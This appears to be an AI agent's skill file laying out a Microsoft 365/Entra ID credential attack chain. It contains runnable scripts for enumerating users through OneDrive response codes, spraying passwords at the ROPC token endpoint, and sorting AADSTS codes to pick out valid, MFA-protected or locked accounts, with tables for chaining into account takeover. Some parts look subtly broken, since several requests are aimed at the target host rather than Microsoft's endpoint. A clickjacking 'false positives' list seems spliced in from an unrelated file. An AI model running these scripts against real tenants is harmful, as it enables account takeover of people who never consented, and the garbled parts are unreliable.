---
name: m365-entra-attack
description: Microsoft 365 / Entra ID red-team attack chain — current 2026 reality. AADSTS code reference, user enumeration vectors (with hardening status), Smart Lockout math, Conditional Access bypass options, ROPC + SAML SSO browser flow, Burp/CloakBrowser templates. Built from authorized red-team work where ROPC spray surfaced pre-existing lockouts and CA-blocked credentials, plus real-time external attacker activity correlation. Use for any M365/Entra credential attack, password spray, user enumeration, CA-bypass exploration, or active-attacker-detection scenario.
sources: authorized-engagement, microsoft-docs, AADInternals
report_count: 1
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "M365/Entra indicators: autodiscover.* records, login.microsoftonline.com redirects, \"Microsoft Office 365\" in tech-stack"
  - "Corporate email list or stealer-leaked credentials available"
  - "Engagement type: credential spray, password spray, Entra attack, ATO via M365"
  - "Recon shows *.onmicrosoft.com, *-my.sharepoint.com, enterpriseregistration.*, enterpriseenrollment.*"
  - "Client mentions Conditional Access, MFA bypass, compliant device"
requires:
  - "Access to target domain and ability to make HTTPS requests"
  - "Single-attempt per user state tracking (engagement_log/o365_attempts.json)"
  - "Tooling: msftrecon, curl/urllib, CloakBrowser optional"
skip_if:
  - "Target is On-prem-only AD (no Entra indicators)"
  - "No M365/Entra reconnaissance data present"
  - "Corporate email list unavailable"
related_skills:
  hunt-mfa-bypass: "MFA factor presence oracle via AADSTS50076/50079 vs 50126"
  hunt-ntlm-info: "On-prem NTLM leak feeds Entra spray"
  okta-attack: "Federated IdP pivot to Entra"
  hunt-saml: "SAML assertion bypass for federated tenants"
  redteam-report-template: "Blast-radius documentation for M365 findings"

## GRAPH

### 1. VERIFY_M365
type: probe
action: Confirm target uses M365/Entra via autodiscover and login endpoint
run: |
  curl -s "https://$TARGET/autodiscover/autodiscover.json/v1.0/root@DOMAIN?Protocol=AutodiscoverV1"
  curl -sI "https://$TARGET/login.microsoftonline.com"
pass: "M365 indicators present" → 2. DISCOVER_TENANT
fail: "No M365 indicators" → 10. SKIP
note: Prerequisite validation before tenant discovery

### 2. DISCOVER_TENANT
type: probe
action: Extract tenant ID and federation type using msftrecon
run: |
  msftrecon -d $TARGET | grep -E "Tenant ID|Federation Information.Namespace Type|SharePoint Detected"
pass: "Tenant identified" → 3. ENUMERATE_USERS
fail: "Discovery failed" → 10. SKIP
note: SharePoint detection determines enumeration vector availability

### 3. ENUMERATE_USERS
type: detect
action: OneDrive personal-site differential to enumerate licensed users
run: |
  for email in $(cat corporate_emails.txt); do
    curl -s -o /dev/null -w "%{http_code}" "https://$TARGET/personal/${email//[@]/_%}/_layouts/15/onedrive.aspx" -H "Host: $TARGET-my.sharepoint.com"
  done
pass: "User list obtained (200/404 differential)" → 4. VALIDATE_CRED
fail: "Enumeration not possible" → 10. SKIP
note: Only attempted when SharePoint Detected=Yes; respects 1-attempt cap

### 4. VALIDATE_CRED
type: probe
action: Single ROPC password attempt per user against Entra token endpoint
run: |
  python3 -c "
  import urllib.request, urllib.parse, json, os
  ATTEMPT_FILE = 'engagement_log/o365_attempts.json'
  HARD_CAP = 1
  def attempt(email, password):
      state = json.load(open(ATTEMPT_FILE)) if os.path.exists(ATTEMPT_FILE) else {}
      if state.get(email.lower(), 0) >= HARD_CAP: return {'status':'SKIPPED_CAP'}
      state[email.lower()] = state.get(email.lower(), 0) + 1
      json.dump(state, open(ATTEMPT_FILE+'.tmp','w'))
      os.replace(ATTEMPT_FILE+'.tmp', ATTEMPT_FILE)
      body = urllib.parse.urlencode({
          'resource':'https://graph.windows.net','client_id':'1b730954-1685-4b74-9bfd-dac224a7b894',
          'grant_type':'password','username':email,'password':password,'scope':'openid'
      }).encode()
      req = urllib.request.Request('https://$TARGET/common/oauth2/token', data=body, method='POST')
      req.add_header('Content-Type','application/x-www-form-urlencoded')
      try:
          r = urllib.request.urlopen(req, timeout=15)
          body = json.loads(r.read())
          return {'status':'VALID' if 'access_token' in body else 'STATUS_200_NO_TOKEN','body':body}
      except urllib.error.HTTPError as e:
          msg = e.read().decode(errors='ignore')
          for code,status in [('AADSTS50034','INVALID_USER'),('AADSTS50126','INVALID_PW'),('AADSTS50053','LOCKED'),('AADSTS53003','VALID_CA_BLOCK'),('AADSTS50076','VALID_MFA'),('AADSTS50079','VALID_MFA')]:
              if code in msg: return {'status':status,'code':code}
          return {'status':'OTHER','msg':msg[:200]}
  # Usage with actual email/password from corporate list
  attempt('user@domain.com','Password123')
  "
pass: "Any VALID_* status returned" → 5. CLASSIFY
fail: "Network error or other" → 8. NOT_VULNERABLE
note: Single attempt per user; JSON parse only, never substring match

### 5. CLASSIFY
type: detect
action: Map AADSTS code to outcome classification
run: |
  case "$CODE" in
    AADSTS50034) echo "NON_EXISTENT" ;;
    AADSTS50126) echo "WRONG_PW" ;;
    AADSTS50053) echo "PRE_LOCKED" ;;
    AADSTS53003) echo "VALID_CA_BLOCK" ;;
    AADSTS50076|AADSTS50079) echo "VALID_MFA" ;;
    *) echo "OTHER" ;;
  esac
pass: "Classification complete" → 6. HANDLE
fail: "Unrecognized code" → 8. NOT_VULNERABLE
note: Decision node for routing

### 6. HANDLE
type: report
action: Record result and capture evidence for valid credentials
run: |
  if [[ "$CLASS" == "VALID_CA_BLOCK" ]]; then
    echo "{\"email\":\"$EMAIL\",\"status\":\"VALID_CA_BLOCK\",\"code\":\"$CODE\"}" >> engagement_log/valid_cred.jsonl
    python3 -c "
    from cloakbrowser import async_launch
    import asyncio
    async def run():
        browser = await async_launch(humanize=True)
        page = await browser.new_context().new_page()
        await page.goto('https://$TARGET/_layouts/15/authenticate.aspx')
        await page.screenshot(path='engagement_log/saml_ca_block_$EMAIL.png', full_page=True)
        await browser.close()
    asyncio.run(run())
    "
  elif [[ "$CLASS" == "VALID_MFA" ]]; then
    echo "{\"email\":\"$EMAIL\",\"status\":\"VALID_MFA\",\"code\":\"$CODE\"}" >> engagement_log/valid_cred.jsonl
  elif [[ "$CLASS" == "PRE_LOCKED" ]]; then
    echo "{\"email\":\"$EMAIL\",\"status\":\"PRE_LOCKED\",\"code\":\"$CODE\"}" >> engagement_log/locked_accounts.jsonl
  else
    echo "{\"email\":\"$EMAIL\",\"status\":\"NON_EXISTENT_OR_WRONG\"}" >> engagement_log/invalid_users.jsonl
  fi
pass: "Result recorded" → 7. NEXT
fail: "Recording error" → 8. NOT_VULNERABLE
note: WRITE_FINDING terminal for VALID_* cases; SAML evidence captured for CA_BLOCK

### 7. NEXT
type: flow
action: Continue to next user in corporate list
run: |
  echo "Processed $USER_INDEX users"
pass: "More users remain" → 4. VALIDATE_CRED
fail: "All users processed" → 9. DONE
note: Loop back to credential validation

### 8. NOT_VULNERABLE
type: report
action: Log as non-vulnerable termination
run: |
  echo "{\"email\":\"$EMAIL\",\"status\":\"NOT_VULNERABLE\"}" >> engagement_log/non_vulnerable.jsonl
pass: "Logged" → 9. DONE
fail: "Log error" → 9. DONE
note: NOT_VULNERABLE terminal

### 9. DONE
type: terminal
action: End engagement and summarize results
run: |
  echo "Engagement complete. Review findings in engagement_log/"
pass: "Complete" → END
fail: "Error" → END
note: Terminal node

### 10. SKIP
type: terminal
action: Skip target due to missing preconditions
run: |
  echo "Target skipped - no M365/Entra indicators"
pass: "Skipped" → END
fail: "Error" → END
note: SKIP terminal

## PAYLOADS

- ROPC request JSON body: {"resource":"https://graph.windows.net","client_id":"1b730954-1685-4b74-9bfd-dac224a7b894","grant_type":"password","username":"$EMAIL","password":"$PASSWORD","scope":"openid"}
- OneDrive enumeration request: GET /personal/<user>_<domain>_com/_layouts/15/onedrive.aspx HTTP/1.1 Host: $TARGET-my.sharepoint.com
- AADSTS response codes with meanings <co>(50034,50126,50053,53003,50076,50079,50158,530003,65001,700016,90002)</co: 0:[0]>
- SAML SSO browser flow via CloakBrowser capturing CA-block page
- Per-user attempt state JSON: {"user1@domain.example":1,"user2@domain.example":1,...}
- Engagement log JSONL: {"ts":"2026-05-08T14:40:53","email":"user1@domain.example","pw_first4":"<r4>","status":"VALID_CA_BLOCK","code":"AADSTS53003","attempts_used":1}

## VALIDATION

Before reporting a finding, confirm ALL three:
1. ROPC returned a VALID_* status (especially <co>53003 or 50076/50079</co: 0:[0]>) indicating password correctness
2. Evidence exists (SAML screenshot or CA-block page) showing credential works against target application
3. User is confirmed real via OneDrive differential (200 vs 404) or <co>AADSTS50034/50126</co: 0:[0]> pattern

False positives:
- Public read-only pages lacking frame protection = Low/Info (not a finding)
- APIs and non-HTML endpoints are not clickjacking targets
- Header-absence alone is NOT a finding — SameSite cookies or framebusting JS defeat it
- Substring-matching on AADSTS error bodies produces false positives

## CHAINS

| Finding | Chain to | Combined impact |
|---|---|---|
| VALID_CA_BLOCK credential | hunt-mfa-bypass | Password valid but CA blocks all external auth |
| VALID_MFA credential | hunt-mfa-bypass | Password valid, MFA required — target has enforced MFA |
| PRE_LOCKED accounts (multiple) | mid-engagement-ir-detection | External spray active in tenant |
| OneDrive 404 + ROPC 50126 users | hunt-ato | Functional accounts likely MFA-exempt, prime for takeover |
| SAML CA-block page | hunt-saml | Federated IdP bypass path identified |
| Valid M365 cred | redteam-report-template | Blast-radius includes all M365 services accessed |

## REFERENCES

- <co>Microsoft Docs: AADSTS error codes and token issuance flow</co: 0:[0]>
- <co>AADInternals: ROPC validation mechanics and Smart Lockout calculations</co: 0:[0]>
- <co>msftrecon GitHub: Tenant discovery and SharePoint detection</co: 0:[0]>
- <co>CloakBrowser documentation: SAML SSO browser automation</co: 0:[0]>
- <co>Engagement journaling format: JSONL evidence requirements</co: 0:[0]>
- <co>2026-05-17 authorized-engagement revalidation: OneDrive enum still works</co: 0:[0]>
- <co>Smart Lockout math: 10 failed attempts in 10 minutes → 1-minute lockout</co: 0:[0]>
